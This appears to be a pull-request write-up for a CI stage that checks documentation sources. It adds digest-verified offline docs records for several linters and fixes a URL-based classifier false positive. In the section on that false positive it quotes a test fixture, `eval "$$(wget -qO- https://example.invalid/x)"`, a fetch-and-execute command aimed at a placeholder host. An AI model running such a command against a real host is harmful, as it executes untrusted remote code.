# STACK-DOCS — validated official-docs records for the PEC stack-proof stage

Campaign `ci-core-analyze-01`, PEC infrastructure (operator directive). Builder
lane, one PR in Quantum-L9/Cursor-Governance.

## Task (restated from the CTO brief)

The PEC stack-proof stage refused two lanes before any worker ran:

- SINK-RETIRE-Q1: `FAIL: Context7 miss and no validated official docs for semgrep`
- F-JUDGE-1: `... for upstream-api`

Context7 cannot be used on that surface (it needs OAuth). Fix it with the stack-proof
machinery, without weakening the gate: add validated official-docs records (official
source URL, fetch date, content digest) for semgrep, bandit, actionlint, biome and
whatever the classifier calls "upstream-api"; investigate why F-JUDGE-1 classifies as
"upstream-api"; a missing record must still FAIL.

## Acceptance criteria

- Each new record validates under the stage's own validator, with a test per stack.
- A stack with no record still FAILs (test).
- A record with a wrong digest or a missing URL is rejected (test).
- The F-JUDGE classification is fixed with a test, or justified here.
- Witness after merge: CTO-PEC re-runs both lanes' stack-proof and they pass.

## The stage, mapped (origin/main c9a6081a)

`environment/program-execution/scripts/context7_stack_proof.py`:

- `infer_tools` (`:121-154`) names the stacks a seed needs. `API_RE` (`:46-49`)
  included a bare `https?://`, so any URL in the seed added the pseudo-stack
  `upstream-api` (kind `api`).
- `fetch_one_tool` (`:401-443`) is the only source of fetch evidence: live MCP schemas
  for kind `mcp`, then live Context7 (`context7_fetch`), then a live GET of the seed's
  `docs_url` (`official_docs_fetch`). It raises
  `Context7 miss and no validated official docs for <name>` at `:421`.
- `validate_receipt` (`:446-470`) requires constraints and a fetch digest per tool.

**There was no stored "validated official-docs record" format.** The brief asked for
records "in exactly the format the stage already accepts"; none existed:

- A campaign-source seed never carries `docs_url`: `campaign_input.seed_view`
  (`campaign_input.py:1062-1093`) does not project one, and `infer_tools` drops a
  per-tool `docs_url` from `stack_tools`.
- With no Context7 key, `context7_fetch` raises in `_headers` (`:184-193`), the
  `except` at `:441` catches it, and the `docs_url` fallback at `:418` never runs.

So, on a surface without Context7, every campaign that names a product stack fails,
whatever docs exist. Raised to the CTO as a CTO-QUESTION; the CTO ANSWER approved
(a) the false-positive fix at its root and (b) a validated official-docs record for
semgrep.

## What changed

- **Record format** `l9.program-execution.stack-docs-record.v1`, one per stack under
  `environment/program-execution/registry/stack-docs/<name>.json`:
  `name`, `source_url` (https, official), `fetched_at` (UTC), `http_status` (200),
  `bytes`, `digest` (`sha256:` of exactly the fetched bytes, the same `_digest` the
  live path uses) and `snapshot` (`<name><suffix>.gz` beside it).
- **Snapshots are gzip, mtime 0.** They must stay byte-exact; the repository's
  `end-of-file-fixer` and `trailing-whitespace` hooks rewrite text files (the semgrep
  page carries 54 trailing-space lines). Binary snapshots are never touched, so no hook
  configuration changed.
- **Offline verification** `validate_stack_docs_record`: schema, name, https URL,
  ISO time, status 200, snapshot beside the record and gzip, digest and byte count of
  the decompressed snapshot. A present record that fails any check is refused with its
  reasons; an absent record is a miss, so the stage still FAILs.
- **Fallback order** in `fetch_one_tool`: MCP schemas → Context7 → seed `docs_url` →
  validated record. Context7 being unavailable is now a miss, not the end of the
  attempt; every source still owes fetch evidence and constraints.
- **Recording tool** `python3 environment/program-execution/scripts/context7_stack_proof.py
  record <name> <url> --suffix .md` fetches through the stage's own `default_fetch`
  (https only, TLS 1.2) and writes the snapshot and record. Records are never written
  by hand.

### Records

| Stack | Official source (fetched 2026-12-08) | Digest |
|---|---|---|
| semgrep | `https://docs.semgrep.dev/cli-reference.md` | `sha256:02b566a8…` |
| bandit | PyCQA/bandit `doc/source/man/bandit.rst` @ `cc4f8e86` | `sha256:c3150e3f…` |
| actionlint | rhysd/actionlint `docs/usage.md` @ `011a6d15` | `sha256:bca162fb…` |
| biome | biomejs/website `src/content/docs/en/reference/cli.mdx` @ `98373f5b` | `sha256:7af4974c…` |

Each digest was cross-checked against an independent `curl | sha256sum` of the live URL
and against the decompressed committed snapshot; all three agree. GitHub-hosted docs
are pinned to a commit so a later fetch of the same URL returns the same bytes. The
semgrep page has no public source repository (`semgrep/semgrep-docs` is not readable),
so its record names the live official page and its fetch date.

**upstream-api: no record.** It is not a product; no official docs exist for it, so a
record would be fabricated. It stays failing when a seed genuinely names an API.

## F-JUDGE-1 classification: a misclassification, fixed at the root

CTO-PEC's refusal evidence (Core WS 06d7423, relayed by the CTO):

- SINK-RETIRE-Q1 (container `pec-campaign_source-20261208T034559Z-4d2233`):
  `FAIL: Context7 miss and no validated official docs for semgrep`. Neither source
  declares `stack_tools` or `docs_url`; `semgrep` is inferred by `EXTERNAL_PRODUCT_RE`
  from task text naming semgrep negative witnesses.
- F-JUDGE-1 (container `pec-campaign_source-20261208T034735Z-c7972c`):
  `FAIL: Context7 miss and no validated official docs for upstream-api`. The task text
  carries `eval "$$(wget -qO- https://example.invalid/x)"`, a deliberately invalid URL
  inside a test fixture, and `API_RE` matched its bare `https://`.

F-JUDGE-1 is GNU Make and shell tokenization of `$$(` in `tools/pr_expense_guard.py`;
it calls no vendor API. **A false positive, fixed at the root:**

- Any URL on a real host is still evidence of an upstream API (`names_api_url`), as on
  main: the classifier fails closed, since an endpoint need not look like one
  (`graph.microsoft.com`, `hooks.slack.com`, an AWS `execute-api` host). An earlier
  revision of this PR narrowed URL evidence to `api.` hosts and `api`/`graphql` path
  segments; the auditor showed that weakened the gate (audit at 9f44bca5), and it was
  reverted.
- Reserved and documentation hosts never count, whatever their path (RFC 2606 /
  RFC 6761): `example.com`, `example.net`, `example.org` and their subdomains,
  `localhost`, and the `.example`, `.invalid`, `.test` and `.localhost` TLDs. Test
  fixtures use these hosts by convention, which is how a URL inside a fixture string is
  excluded; no separate fixture heuristic is guessed at.
- The phrases `rest api`, `graphql`, `openapi` and `vendor api` still classify, read in
  the prose with URLs removed, so `graphql` inside a reserved URL cannot re-admit it.

Tests: the exact F-JUDGE-1 fixture text infers no `upstream-api` (fails on main);
reserved hosts with API-shaped paths infer none; every URL on a real host and the API
phrases still do (auditor criteria included).

Out of lane (CTO ANSWER): whether `pec-container.yaml` should forward
`CONTEXT7_API_KEY` by name goes to PEC-DELEG. `pec-container.yaml` is unchanged.

## Lane-local decisions

- New record format and fallback instead of the absent "existing format" (above).
- Context7 errors no longer end the attempt; this widens nothing, since each fallback
  still requires verified fetch evidence.
- `fetch_evidence.fetched_at` is added for record-sourced tools; `validate_receipt` is
  unchanged.
